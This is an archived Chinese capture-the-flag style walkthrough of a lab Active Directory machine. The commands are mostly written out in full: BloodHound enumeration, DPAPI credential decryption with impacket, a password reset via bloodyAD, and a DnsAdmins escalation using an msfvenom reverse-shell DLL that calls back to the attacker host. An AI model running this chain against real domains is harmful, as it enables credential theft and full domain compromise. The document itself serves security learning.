---
title: 群友靶机-bicker
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/08/25/bicker
published_at: '2025-08-25'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- DnsAdmins
- DPAPI
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:0169424f85c6d46ce6433ab0707622d059e75948bb4146bcf13350e3d89cfde0
---

> **原文标题**：群友靶机-bicker
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/08/25/bicker>
> **发布日期**：2025-08-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

水一篇

## 信息收集

先扫一下拿到ip192.168.111.193
再做一些全端口扫描

```powershell
PORT     STATE    SERVICE       VERSION
53/tcp   open     domain        Simple DNS Plus
88/tcp   open     kerberos-sec  Microsoft Windows Kerberos (server time: 2025-08-16 12:54:54Z)
135/tcp  open     msrpc         Microsoft Windows RPC
389/tcp  open     ldap          Microsoft Windows Active Directory LDAP (Domain: bicker.com0., Site: Default-First-Site-Name)
445/tcp  open     microsoft-ds?
464/tcp  open     kpasswd5?
593/tcp  open     ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open     tcpwrapped
3268/tcp open     ldap          Microsoft Windows Active Directory LDAP (Domain: bicker.com0., Site: Default-First-Site-Name)
3269/tcp open     tcpwrapped
3389/tcp open     ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=dc.bicker.com
| Not valid before: 2025-08-14T00:52:33
|_Not valid after:  2026-02-13T00:52:33
| rdp-ntlm-info:
|   Target_Name: BICKER
|   NetBIOS_Domain_Name: BICKER
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: bicker.com
|   DNS_Computer_Name: dc.bicker.com
|   Product_Version: 10.0.20348
|_  System_Time: 2025-08-16T12:54:59+00:00
|_ssl-date: 2025-08-16T12:55:39+00:00; 0s from scanner time.
5958/tcp filtered unknown
9389/tcp open     mc-nmf        .NET Message Framing
MAC Address: 00:0C:29:30:09:95 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|11|2016 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (97%), Microsoft Windows 11 21H2 (91%), Microsoft Windows Server 2016 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_nbstat: NetBIOS name: DC, NetBIOS user: <unknown>, NetBIOS MAC: 00:0c:29:30:09:95 (VMware)
| smb2-time:
|   date: 2025-08-16T12:54:59
|_  start_date: N/A

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 68.73 seconds
```

### SMB

smb可以发现一个puppy.jpg

![image-20250818092028053](./images/01.webp)

图片属性发现bilibili和一个uid

![image-20250818092105380](./images/02.webp)

### 域用户枚举

发现一个lihua用户，但是没有什么用（tindalos是虚拟机页面看到的，应该不知道这个的，笑

![image-20250818092413363](./images/03.webp)

### bilibili

其它没发现什么了，在b站搜那个uid

![image-20250818130658029](./images/04.webp)

在用户的投稿发现一个密码

![image-20250818130810545](./images/05.webp)

## user

有一个密码，但是rdp不上去：tindalos/Th3C@ll0fCtHu1hu!

![image-20250818131033009](./images/06.webp)

使用evil-winrm登录成功

```bash
evil-winrm -i 192.168.111.193 -u tindalos -p Th3C@ll0fCtHu1hu!
```

![image-20250818131326290](./images/07.webp)

![image-20250818131439440](./images/08.webp)

## Administrator

查看tindalos所在用户组

```powershell
*Evil-WinRM* PS C:\Users\tindalos\Documents> net localgroup

\\DC 的别名

-------------------------------------------------------------------------------
*Access Control Assistance Operators
*Account Operators
*Administrators
*Allowed RODC Password Replication Group
*Backup Operators
*Cert Publishers
*Certificate Service DCOM Access
*Cryptographic Operators
*Denied RODC Password Replication Group
*Distributed COM Users
*DnsAdmins
*Event Log Readers
*Guests
*Hyper-V Administrators
*IIS_IUSRS
*Incoming Forest Trust Builders
*Network Configuration Operators
*Performance Log Users
*Performance Monitor Users
*Pre-Windows 2000 Compatible Access
*Print Operators
*RAS and IAS Servers
*RDS Endpoint Servers
*RDS Management Servers
*RDS Remote Access Servers
*Remote Desktop Users
*Remote Management Users
*Replicator
*Server Operators
*Storage Replica Administrators
*Terminal Server License Servers
*Users
*Windows Authorization Access Group
```

tindalos是DnsAdmins用户组

> 现在能给dns服务注册一个插件dll，我们能将其替换为恶意dll，之后等待机器重启，或者能操控 dns服务重启后，我们会在服务自检断开前获得少于一分钟的system权限

所以其实现在就能提权了，只不过需要我们手动重启机器，太不优雅了。

继续信息收集

发现几个其它用户以及一个WD白名单目录

![image-20250818131647641](./images/09.webp)

用bloodhound抓一遍

```bash
python bloodhound.py -u tindalos -p Th3C@ll0fCtHu1hu! -d bicker.com -dc dc.bicker.com  -c all --dns-tcp -ns 192.168.111.193 --auth-method ntlm --zip
```

![image-20250818132052660](./images/10.webp)

查看发现存在DNSRESTARTERS组，也就是说jianyin用户可以重启dns服务来加载dll

![image-20250818140106743](./images/11.webp)

又发现LIHUA用户是账号操作组，可以直接修改JIANYIN用户密码

![image-20250818135210452](./images/12.webp)

那现在的问题就是怎么拿到LIHUA用户了。

看DPAPI信息，在Roaming里面找到域凭证

![image-20250818141248381](./images/13.webp)

拿到凭证，再拿masterkey

![image-20250818142351952](./images/14.webp)

现在有tindalos的SID，密码和masterkey

```bash
impacket-dpapi masterkey -file cb5f08bd-480d-4d6e-9d2d-1d18c94fcb74 -sid S-1-5-21-298176814-2846777796-698167141-1103 -password Th3C@ll0fCtHu1hu!
```

![image-20250818144626167](./images/15.webp)

现在再用masterkey解凭证

```bash
impacket-dpapi credential -file A2E4656BCBABFD9279E090E8482A7141 -key 0x0ff22e711e14912c168ec3943e2478081930413b24795f45028bf15992aebc0b5b0954128398441a4c2578c90e5c2da71bc678d8d5a4e66836e9f083e20eeb27
```

![image-20250818144755402](./images/16.webp)

现在有lihua的密码了。改一下jianyin用户密码

```bash
bloodyAD --host 192.168.111.193 -d bicker -u lihua -p 'hello%2633' set password jianyin Password@973
```

msf制作dll

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.111.164 LPORT=2333 -f dll -o film.dll
```

下载dll

```powershell
Invoke-WebRequest -Uri "http://192.168.111.164:8888/film.dll" -OutFile "C:\wirteTEMP\film.dll"
```

替换dll

```powershell
dnscmd.exe /config /serverlevelplugindll C:\wirteTEMP\film.dll
```

![image-20250818153314997](./images/17.webp)

使用jianyin用户重启dns服务，加载dll

```bash
evil-winrm -i 192.168.111.193 -u jianyin -p 'Password@973'

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\jianyin\Documents> stop-service dns
*Evil-WinRM* PS C:\Users\jianyin\Documents> get-service dns

Status   Name               DisplayName
------   ----               -----------
Stopped  dns                DNS Server

*Evil-WinRM* PS C:\Users\jianyin\Documents> start-service dns
```

成功接受到shell

![image-20250818154057456](./images/18.webp)

顺便上了个vshell

![image-20250818154047497](./images/19.webp)
